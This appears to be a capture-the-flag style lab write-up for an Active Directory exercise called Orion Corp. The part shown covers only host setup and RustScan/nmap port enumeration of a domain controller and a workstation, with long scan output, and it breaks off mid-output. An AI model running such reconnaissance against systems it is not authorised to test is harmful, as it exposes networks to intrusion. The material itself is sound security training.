---
title: "HackSmarter - Orion Corp (Easy)"
date: 2026-12-21 22:33:13 +0800
categories: [Security Labs, Hack Smarter]
tags: [Active Directory, Windows]
---
# Orion Corp (Easy)

## **Objective**

Orion Corp has hired you to perform an internal penetration test against two machines within their network. Your task is to identify all vulnerabilities and (if possible) elevate your privileges to Domain Admin.

### **Initial Access**

The client has provided you with VPN access to their network, but no credentials.

The network contains 2 machines, one is the Domain Controller (`DC01.orion.local`) and the other is a Workstation (`WS-IT.orion.local`).

![image.png](assets/images/Orion_Corp/image.png)

I will just follow the given hostnames and add them to the `/etc/hosts` file first.

```bash
10.0.0.5    DC01.orion.local
10.0.0.6    WS-IT.orion.local
```

---

## Enumeration

We will start by enumerating the Domain Controller (DC), then the Workstation (WS).

### DC Port Scan

We can use RustScan to enumerate all the open ports. I will just use the `-A` flag to run all the scripts and the `-oN` flag to store the results in a log file. 

The command I used is:
```bash
rustscan -a DC01.orion.local -- -A -oN dc01.log
```

<details markdown="1">
<summary><b>RustScan Full output</b></summary>

```bash
└─$ rustscan -a DC01.orion.local -- -A -oN dc01.log

...

Scanning DC01.orion.local (10.0.0.5) [24 ports]
Discovered open port 135/tcp on 10.0.0.5
Discovered open port 3389/tcp on 10.0.0.5
Discovered open port 53/tcp on 10.0.0.5
Discovered open port 445/tcp on 10.0.0.5
Discovered open port 139/tcp on 10.0.0.5
Discovered open port 3269/tcp on 10.0.0.5
Discovered open port 49666/tcp on 10.0.0.5
Discovered open port 389/tcp on 10.0.0.5
Discovered open port 49720/tcp on 10.0.0.5
Discovered open port 49693/tcp on 10.0.0.5
Discovered open port 49668/tcp on 10.0.0.5
Discovered open port 593/tcp on 10.0.0.5
Discovered open port 49738/tcp on 10.0.0.5
Discovered open port 49811/tcp on 10.0.0.5
Discovered open port 49671/tcp on 10.0.0.5
Discovered open port 464/tcp on 10.0.0.5
Discovered open port 88/tcp on 10.0.0.5
Discovered open port 3268/tcp on 10.0.0.5
Discovered open port 636/tcp on 10.0.0.5
Discovered open port 49676/tcp on 10.0.0.5
Discovered open port 49675/tcp on 10.0.0.5
Discovered open port 49664/tcp on 10.0.0.5
Discovered open port 5985/tcp on 10.0.0.5
Discovered open port 9389/tcp on 10.0.0.5
...

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-12-19 13:39:01Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: orion.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.orion.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.orion.local
| Issuer: commonName=orion-DC01-CA/domainComponent=orion
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-03T16:27:30
| Not valid after:  2027-10-03T16:27:30
| MD5:     4a14 7363 1a5a 86ec ed24 876c feeb 6666
| SHA-1:   13c6 0c15 90e5 144a 9274 fc8c 7bc4 b1d2 8fbc 5f45
| SHA-256: 0ef1 1b2f 5005 fd57 fd68 8352 55de a90f ceec 2915 bb9f 2670 0fe6 8d8b f5d3 980b
| -----BEGIN CERTIFICATE-----
| MIIGKTCCBRGgAwIBAgITQwAAAAIajE0DoiMyvwAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBGMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFTATBgoJkiaJk/IsZAEZFgVvcmlv
| bjEWMBQGA1UEAxMNb3Jpb24tREMwMS1DQTAeFw0yNjEwMDMxNjI3MzBaFw0yNzEw
| MDMxNjI3MzBaMBsxGTAXBgNVBAMTEERDMDEub3Jpb24ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDThWRF/wk3Zq4Cn7JugEwVfGXT1Rn/cTK5
| v7+CusuC+TkVbegdPY9LmCM894Fl/Qzy18+6cA8YbA0KoNHLJut/dpjidh2TQ0N+
| E/S970+4oSUbBV52DqQtfw1TzSghe8juN5oNb99G/yr2FMpU/0kBFVzNwNmkZCYG
| hjsTG6b2hh5SRmcsodzHigMoQ64Wn4NUz86KMn9ujLDVZm2tXZZDxTEHJrI/e0FV
| D755IJB0dDE/V1UT4W4T33o8/fvbp7ds7tgkF3LSn1Xeeor7rGe8/7IAoqi30L6g
| 3YTf8Kf7hXU6xgNWGQQXFRLE1NnZw3/FIwu5Hb6ZYXsfI2+Pu+X5AgMBAAGjggM5
| MIIDNTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwA
| bABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQE
| AwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0D
| BAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJ
| YIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBTwHbbTM0z+
| vA2OasZS48gWkgqeQDAfBgNVHSMEGDAWgBSum2+bOr/0T0PVFeKKAQf5l8LPbDCB
| yAYDVR0fBIHAMIG9MIG6oIG3oIG0hoGxbGRhcDovLy9DTj1vcmlvbi1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG/BggrBgEFBQcBAQSBsjCBrzCBrAYIKwYBBQUHMAKGgZ9sZGFw
| Oi8vL0NOPW9yaW9uLURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNl
| cnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9
| bG9jYWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRp
| b25BdXRob3JpdHkwPAYDVR0RBDUwM6AfBgkrBgEEAYI3GQGgEgQQWUEyrJTsHEC8
| VXhwZm3iUIIQREMwMS5vcmlvbi5sb2NhbDBOBgkrBgEEAYI3GQIEQTA/oD0GCisG
| AQQBgjcZAgGgLwQtUy0xLTUtMjEtMjg1MDM3NTI0LTM4MDA3NTg1ODctMzY0MTQz
| OTc5Mi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQAdqxYrPR2cixMj4ADcEoY5SShK
| JYF8AjU46vMHACQeuEH/q+PkRbZwV5fd67O76LGk9IxPSFRvjnuXBfb9kTEp1zeF
| 58qnP26CCnY1FBxkzxD56m879jI327wQns+ybEM3NjAyHlL2ygrFYtJ5giAS/i2/
| pg6RfKBXj8w7D5hh75+1Rt53U7JrdlXhTl/XMrAveJKgRo1lUFv3uUGRGA/6LAwB
| nSp2GGyQR3iDFJT3edgyJwhCrtSFMafOV4hRx4mLNXAXdp4U4aBJ9/Tm/G9eRvLK
| w13O76EY2DrDiQjoea8i/qVOMHsHac3LL07jot22W0CCtqIkj4MUMuLbTiMy
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: orion.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.orion.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.orion.local
| Issuer: commonName=orion-DC01-CA/domainComponent=orion
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-03T16:27:30
| Not valid after:  2027-10-03T16:27:30
| MD5:     4a14 7363 1a5a 86ec ed24 876c feeb 6666
| SHA-1:   13c6 0c15 90e5 144a 9274 fc8c 7bc4 b1d2 8fbc 5f45
| SHA-256: 0ef1 1b2f 5005 fd57 fd68 8352 55de a90f ceec 2915 bb9f 2670 0fe6 8d8b f5d3 980b
| -----BEGIN CERTIFICATE-----
| MIIGKTCCBRGgAwIBAgITQwAAAAIajE0DoiMyvwAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBGMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFTATBgoJkiaJk/IsZAEZFgVvcmlv
| bjEWMBQGA1UEAxMNb3Jpb24tREMwMS1DQTAeFw0yNjEwMDMxNjI3MzBaFw0yNzEw
| MDMxNjI3MzBaMBsxGTAXBgNVBAMTEERDMDEub3Jpb24ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDThWRF/wk3Zq4Cn7JugEwVfGXT1Rn/cTK5
| v7+CusuC+TkVbegdPY9LmCM894Fl/Qzy18+6cA8YbA0KoNHLJut/dpjidh2TQ0N+
| E/S970+4oSUbBV52DqQtfw1TzSghe8juN5oNb99G/yr2FMpU/0kBFVzNwNmkZCYG
| hjsTG6b2hh5SRmcsodzHigMoQ64Wn4NUz86KMn9ujLDVZm2tXZZDxTEHJrI/e0FV
| D755IJB0dDE/V1UT4W4T33o8/fvbp7ds7tgkF3LSn1Xeeor7rGe8/7IAoqi30L6g
| 3YTf8Kf7hXU6xgNWGQQXFRLE1NnZw3/FIwu5Hb6ZYXsfI2+Pu+X5AgMBAAGjggM5
| MIIDNTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwA
| bABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQE
| AwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0D
| BAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJ
| YIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBTwHbbTM0z+
| vA2OasZS48gWkgqeQDAfBgNVHSMEGDAWgBSum2+bOr/0T0PVFeKKAQf5l8LPbDCB
| yAYDVR0fBIHAMIG9MIG6oIG3oIG0hoGxbGRhcDovLy9DTj1vcmlvbi1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG/BggrBgEFBQcBAQSBsjCBrzCBrAYIKwYBBQUHMAKGgZ9sZGFw
| Oi8vL0NOPW9yaW9uLURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNl
| cnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9
| bG9jYWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRp
| b25BdXRob3JpdHkwPAYDVR0RBDUwM6AfBgkrBgEEAYI3GQGgEgQQWUEyrJTsHEC8
| VXhwZm3iUIIQREMwMS5vcmlvbi5sb2NhbDBOBgkrBgEEAYI3GQIEQTA/oD0GCisG
| AQQBgjcZAgGgLwQtUy0xLTUtMjEtMjg1MDM3NTI0LTM4MDA3NTg1ODctMzY0MTQz
| OTc5Mi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQAdqxYrPR2cixMj4ADcEoY5SShK
| JYF8AjU46vMHACQeuEH/q+PkRbZwV5fd67O76LGk9IxPSFRvjnuXBfb9kTEp1zeF
| 58qnP26CCnY1FBxkzxD56m879jI327wQns+ybEM3NjAyHlL2ygrFYtJ5giAS/i2/
| pg6RfKBXj8w7D5hh75+1Rt53U7JrdlXhTl/XMrAveJKgRo1lUFv3uUGRGA/6LAwB
| nSp2GGyQR3iDFJT3edgyJwhCrtSFMafOV4hRx4mLNXAXdp4U4aBJ9/Tm/G9eRvLK
| w13O76EY2DrDiQjoea8i/qVOMHsHac3LL07jot22W0CCtqIkj4MUMuLbTiMy
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: orion.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.orion.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.orion.local
| Issuer: commonName=orion-DC01-CA/domainComponent=orion
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-03T16:27:30
| Not valid after:  2027-10-03T16:27:30
| MD5:     4a14 7363 1a5a 86ec ed24 876c feeb 6666
| SHA-1:   13c6 0c15 90e5 144a 9274 fc8c 7bc4 b1d2 8fbc 5f45
| SHA-256: 0ef1 1b2f 5005 fd57 fd68 8352 55de a90f ceec 2915 bb9f 2670 0fe6 8d8b f5d3 980b
| -----BEGIN CERTIFICATE-----
| MIIGKTCCBRGgAwIBAgITQwAAAAIajE0DoiMyvwAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBGMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFTATBgoJkiaJk/IsZAEZFgVvcmlv
| bjEWMBQGA1UEAxMNb3Jpb24tREMwMS1DQTAeFw0yNjEwMDMxNjI3MzBaFw0yNzEw
| MDMxNjI3MzBaMBsxGTAXBgNVBAMTEERDMDEub3Jpb24ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDThWRF/wk3Zq4Cn7JugEwVfGXT1Rn/cTK5
| v7+CusuC+TkVbegdPY9LmCM894Fl/Qzy18+6cA8YbA0KoNHLJut/dpjidh2TQ0N+
| E/S970+4oSUbBV52DqQtfw1TzSghe8juN5oNb99G/yr2FMpU/0kBFVzNwNmkZCYG
| hjsTG6b2hh5SRmcsodzHigMoQ64Wn4NUz86KMn9ujLDVZm2tXZZDxTEHJrI/e0FV
| D755IJB0dDE/V1UT4W4T33o8/fvbp7ds7tgkF3LSn1Xeeor7rGe8/7IAoqi30L6g
| 3YTf8Kf7hXU6xgNWGQQXFRLE1NnZw3/FIwu5Hb6ZYXsfI2+Pu+X5AgMBAAGjggM5
| MIIDNTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwA
| bABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQE
| AwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0D
| BAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJ
| YIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBTwHbbTM0z+
| vA2OasZS48gWkgqeQDAfBgNVHSMEGDAWgBSum2+bOr/0T0PVFeKKAQf5l8LPbDCB
| yAYDVR0fBIHAMIG9MIG6oIG3oIG0hoGxbGRhcDovLy9DTj1vcmlvbi1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG/BggrBgEFBQcBAQSBsjCBrzCBrAYIKwYBBQUHMAKGgZ9sZGFw
| Oi8vL0NOPW9yaW9uLURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNl
| cnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9
| bG9jYWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRp
| b25BdXRob3JpdHkwPAYDVR0RBDUwM6AfBgkrBgEEAYI3GQGgEgQQWUEyrJTsHEC8
| VXhwZm3iUIIQREMwMS5vcmlvbi5sb2NhbDBOBgkrBgEEAYI3GQIEQTA/oD0GCisG
| AQQBgjcZAgGgLwQtUy0xLTUtMjEtMjg1MDM3NTI0LTM4MDA3NTg1ODctMzY0MTQz
| OTc5Mi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQAdqxYrPR2cixMj4ADcEoY5SShK
| JYF8AjU46vMHACQeuEH/q+PkRbZwV5fd67O76LGk9IxPSFRvjnuXBfb9kTEp1zeF
| 58qnP26CCnY1FBxkzxD56m879jI327wQns+ybEM3NjAyHlL2ygrFYtJ5giAS/i2/
| pg6RfKBXj8w7D5hh75+1Rt53U7JrdlXhTl/XMrAveJKgRo1lUFv3uUGRGA/6LAwB
| nSp2GGyQR3iDFJT3edgyJwhCrtSFMafOV4hRx4mLNXAXdp4U4aBJ9/Tm/G9eRvLK
| w13O76EY2DrDiQjoea8i/qVOMHsHac3LL07jot22W0CCtqIkj4MUMuLbTiMy
|_-----END CERTIFICATE-----
3269/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: orion.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.orion.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.orion.local
| Issuer: commonName=orion-DC01-CA/domainComponent=orion
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-03T16:27:30
| Not valid after:  2027-10-03T16:27:30
| MD5:     4a14 7363 1a5a 86ec ed24 876c feeb 6666
| SHA-1:   13c6 0c15 90e5 144a 9274 fc8c 7bc4 b1d2 8fbc 5f45
| SHA-256: 0ef1 1b2f 5005 fd57 fd68 8352 55de a90f ceec 2915 bb9f 2670 0fe6 8d8b f5d3 980b
| -----BEGIN CERTIFICATE-----
| MIIGKTCCBRGgAwIBAgITQwAAAAIajE0DoiMyvwAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBGMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFTATBgoJkiaJk/IsZAEZFgVvcmlv
| bjEWMBQGA1UEAxMNb3Jpb24tREMwMS1DQTAeFw0yNjEwMDMxNjI3MzBaFw0yNzEw
| MDMxNjI3MzBaMBsxGTAXBgNVBAMTEERDMDEub3Jpb24ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDThWRF/wk3Zq4Cn7JugEwVfGXT1Rn/cTK5
| v7+CusuC+TkVbegdPY9LmCM894Fl/Qzy18+6cA8YbA0KoNHLJut/dpjidh2TQ0N+
| E/S970+4oSUbBV52DqQtfw1TzSghe8juN5oNb99G/yr2FMpU/0kBFVzNwNmkZCYG
| hjsTG6b2hh5SRmcsodzHigMoQ64Wn4NUz86KMn9ujLDVZm2tXZZDxTEHJrI/e0FV
| D755IJB0dDE/V1UT4W4T33o8/fvbp7ds7tgkF3LSn1Xeeor7rGe8/7IAoqi30L6g
| 3YTf8Kf7hXU6xgNWGQQXFRLE1NnZw3/FIwu5Hb6ZYXsfI2+Pu+X5AgMBAAGjggM5
| MIIDNTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwA
| bABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQE
| AwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0D
| BAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJ
| YIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBTwHbbTM0z+
| vA2OasZS48gWkgqeQDAfBgNVHSMEGDAWgBSum2+bOr/0T0PVFeKKAQf5l8LPbDCB
| yAYDVR0fBIHAMIG9MIG6oIG3oIG0hoGxbGRhcDovLy9DTj1vcmlvbi1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG/BggrBgEFBQcBAQSBsjCBrzCBrAYIKwYBBQUHMAKGgZ9sZGFw
| Oi8vL0NOPW9yaW9uLURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNl
| cnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9b3Jpb24sREM9
| bG9jYWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRp
| b25BdXRob3JpdHkwPAYDVR0RBDUwM6AfBgkrBgEEAYI3GQGgEgQQWUEyrJTsHEC8
| VXhwZm3iUIIQREMwMS5vcmlvbi5sb2NhbDBOBgkrBgEEAYI3GQIEQTA/oD0GCisG
| AQQBgjcZAgGgLwQtUy0xLTUtMjEtMjg1MDM3NTI0LTM4MDA3NTg1ODctMzY0MTQz
| OTc5Mi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQAdqxYrPR2cixMj4ADcEoY5SShK
| JYF8AjU46vMHACQeuEH/q+PkRbZwV5fd67O76LGk9IxPSFRvjnuXBfb9kTEp1zeF
| 58qnP26CCnY1FBxkzxD56m879jI327wQns+ybEM3NjAyHlL2ygrFYtJ5giAS/i2/
| pg6RfKBXj8w7D5hh75+1Rt53U7JrdlXhTl/XMrAveJKgRo1lUFv3uUGRGA/6LAwB
| nSp2GGyQR3iDFJT3edgyJwhCrtSFMafOV4hRx4mLNXAXdp4U4aBJ9/Tm/G9eRvLK
| w13O76EY2DrDiQjoea8i/qVOMHsHac3LL07jot22W0CCtqIkj4MUMuLbTiMy
|_-----END CERTIFICATE-----
3389/tcp  open  ms-wbt-server syn-ack ttl 127
| rdp-ntlm-info: 
|   Target_Name: ORION
|   NetBIOS_Domain_Name: ORION
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: orion.local
|   DNS_Computer_Name: DC01.orion.local
|   DNS_Tree_Name: orion.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-19T13:40:08+00:00
| ssl-cert: Subject: commonName=DC01.orion.local
| Issuer: commonName=DC01.orion.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-02T15:11:15
| Not valid after:  2027-04-03T15:11:15
| MD5:     9d39 8b55 1e05 1f19 e69d b919 3911 c884
| SHA-1:   20e9 65f8 6898 b42d 5c56 7903 9eb9 6508 317e 60d0
| SHA-256: 468f 41fd a1ef 7857 a684 9375 ccf7 dd21 9e97 04e8 ba12 76b6 e666 1400 27ff c502
| -----BEGIN CERTIFICATE-----
| MIIC5DCCAcygAwIBAgIQYPd6v+bHRKxDn9kbWBb4IzANBgkqhkiG9w0BAQsFADAb
| MRkwFwYDVQQDExBEQzAxLm9yaW9uLmxvY2FsMB4XDTI2MTAwMjE1MTExNVoXDTI3
| MDQwMzE1MTExNVowGzEZMBcGA1UEAxMQREMwMS5vcmlvbi5sb2NhbDCCASIwDQYJ
| KoZIhvcNAQEBBQADggEPADCCAQoCggEBAKHs4GWoPmcorZYxmXFuBS8LUXcGkRrU
| ryUgIwjSnV18H+3hRm+orG9rXwxaKtzeQlWk2++1V7pX9V+zHkv9FqnbnTEGRgkF
| m1MhwFEjkeiqiZuuKQDGXbZdGExm5GdHkhIZTpgAPdGyFw6B/4qIi3jrf57FVXEb
| NO7znrVnNeS2yUVldp0pbVMIgXrjDrAFkfRD3VSzjuBAsQLNCPPpnQWGeoUM0gVn
| P1SAKbrhwac+ZMbDeKERnDWBjycr5AYOBk3uAcKDb4/dYWvszXMLfO9hqnv7SXoO
| myyO9yEmHyIZKTXlIgcJOzWGNjnHNWH+TSEnwVjkdfkCMIDaPuKeSDUCAwEAAaMk
| MCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqGSIb3DQEB
| CwUAA4IBAQCee6VQD9WkZn4wAcA/vixb8CMkiCU0XdR3x/LD4YYH6QKzi3+AxPZO
| V3/YDaCTFgh+puE5LD71OZlms/G4Ftf+H+EXYNVQ/JSaeKdn8sVFp/oo6lpaL3qu
| DgsafM5UiDsIr6qB+ItiDIZj8gZK6oirMNs1y6MT3I4WjCia0PwYSQq02v4ya+2J
| 5+MfrHTTzPq7Zo1bm5wk7yAbOAApml394T92JDJS0PWg5knQ3RtiS/CQMg9h8kZz
| bTFrakKsfw8JWtm8vO0W9VdWtySxrtXh4NsQfoTzaMLR+wWXbSmxqkAv2vg/qfrd
| T/owA8kx3/pMUOuJrA8WxH56xF9GM0QH
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49666/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49671/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49675/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49676/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
49693/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49720/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49738/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49811/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/19%Time=6B2688FB%P=x86_64-pc-linux-gnu%r(T
SF:erminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02
SF:\0\0\0");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
```

</details>

From the result, we can see SMB is open. We will take a look after the WS enumeration.

There are also WinRM, LDAP, and RDP, and we will consider them after valid credentials. 

---

### WS Port Scan

We can use the same RustScan command to scan the workstation.

The command is:
```bash
└─$ rustscan -a WS-IT.orion.local -- -A -oN WS.log
```

<details markdown="1">
<summary><b>RustScan Full output</b></summary>

```bash
└─$ rustscan -a WS-IT.orion.local -- -A -oN WS.log

...

Scanning WS-IT.orion.local (10.0.0.6) [7 ports]
Discovered open port 3389/tcp on 10.0.0.6
Discovered open port 135/tcp on 10.0.0.6
Discovered open port 139/tcp on 10.0.0.6
Discovered open port 445/tcp on 10.0.0.6
Discovered open port 49669/tcp on 10.0.0.6
Discovered open port 49668/tcp on 10.0.0.6
Discovered open port 5985/tcp on 10.0.0.6
Completed SYN Stealth Scan at 21:39, 0.27s elapsed (7 total ports)

...

PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack ttl 127
3389/tcp  open  ms-wbt-server syn-ack ttl 127
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info: 
|   Target_Name: ORION
|   NetBIOS_Domain_Name: ORION
|   NetBIOS_Computer_Name: WS-IT
|   DNS_Domain_Name: orion.local
|   DNS_Computer_Name: WS-IT.orion.local
|   DNS_Tree_Name: orion.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-19T13:40:41+00:00
| ssl-cert: Subject: commonName=WS-IT.orion.local
| Issuer: commonName=WS-IT.orion.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-02T15:45:35
| Not valid after:  2027-04-03T15:45:35
| MD5:     2f8c a10b 70b8 4159 3b01 2152 a10f 704d
| SHA-1:   75cf 5319 f457 7e6e 88be f34d d063 ecbf 742e a31f
